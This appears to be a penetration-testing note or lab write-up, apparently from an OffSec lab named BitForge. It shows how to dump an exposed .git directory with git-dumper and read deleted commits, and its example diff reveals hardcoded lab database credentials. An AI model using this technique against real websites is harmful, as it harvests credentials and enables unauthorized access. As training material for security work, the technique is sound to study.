Sometimes, we are able to discover that some websites have its .git directory accesible to us, if we found .git directory or any similar stuff, we can use git-dumper to dump its content then use git to interact with it locally, this is exceptionally useful as all credentials, secrets or code included in the commit (history included, doesnt matter if it is removed in the current commit), we can use git to find them out

-Using git dumper to dump git
```
git-dumper <path_to_.git> <output_folder_name>
Ex: git-dumper http://bitforge.lab/.git/ website
```

Below is some common git command thats useful:
```
git log - show commit history and message
git show <commithash> - show the diff (whats been added or removed)
```

Example from BitForge:
```
──(catalyst㉿kali)-[~/Desktop/OffsecLabs/BitForge/website]
└─$ git log                                                          
commit 1ce700a508aec3d5e4d4aa1b128a662f2c85f5ad (HEAD -> main)
Author: McSam Ardayfio <mcsam@bitforge.lab>
Date:   Mon Dec 16 16:44:48 2024 +0000

    created .env to store the database configuration

commit eaf6c81951775e4202e40762b3300cc936cf4df1
Author: McSam Ardayfio <mcsam@bitforge.lab>
Date:   Mon Dec 16 16:44:05 2024 +0000

    removing db-config due to hard coded credentials

commit 18833b811e967ab8bec631344a6809aa4af59480
Author: McSam Ardayfio <mcsam@bitforge.lab>
Date:   Mon Dec 16 16:43:08 2024 +0000

    added the database configuration

commit f4f6de69896baa2ecbb1084e604be81343833bfa
Author: McSam Ardayfio <mcsam@bitforge.lab>
Date:   Mon Dec 16 16:41:54 2024 +0000

    setting up login and index page for the BitForge website
                                                                                                                                                  
┌──(catalyst㉿kali)-[~/Desktop/OffsecLabs/BitForge/website]
└─$ git show eaf6c81951775e4202e40762b3300cc936cf4df1
commit eaf6c81951775e4202e40762b3300cc936cf4df1
Author: McSam Ardayfio <mcsam@bitforge.lab>
Date:   Mon Dec 16 16:44:05 2024 +0000

    removing db-config due to hard coded credentials

diff --git a/db-config.php b/db-config.php
deleted file mode 100644
index c1d2b96..0000000
--- a/db-config.php
+++ /dev/null
@@ -1,19 +0,0 @@
-<?php
-// Database configuration
-$dbHost = 'localhost'; // Change if your database is hosted elsewhere
-$dbName = 'bitforge_customer_db';
-$username = 'BitForgeAdmin';
-$password = 'B1tForG3S0ftw4r3S0lutions';
-
-try {
-    $dsn = "mysql:host=$dbHost;dbname=$dbName;charset=utf8mb4";
-    $pdo = new PDO($dsn, $username, $password);
-
-    $pdo->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);
-
-    echo "Connected successfully to the database!";
-} catch (PDOException $e) {
-    echo "Connection failed: " . $e->getMessage();
-}
-?>
-
```

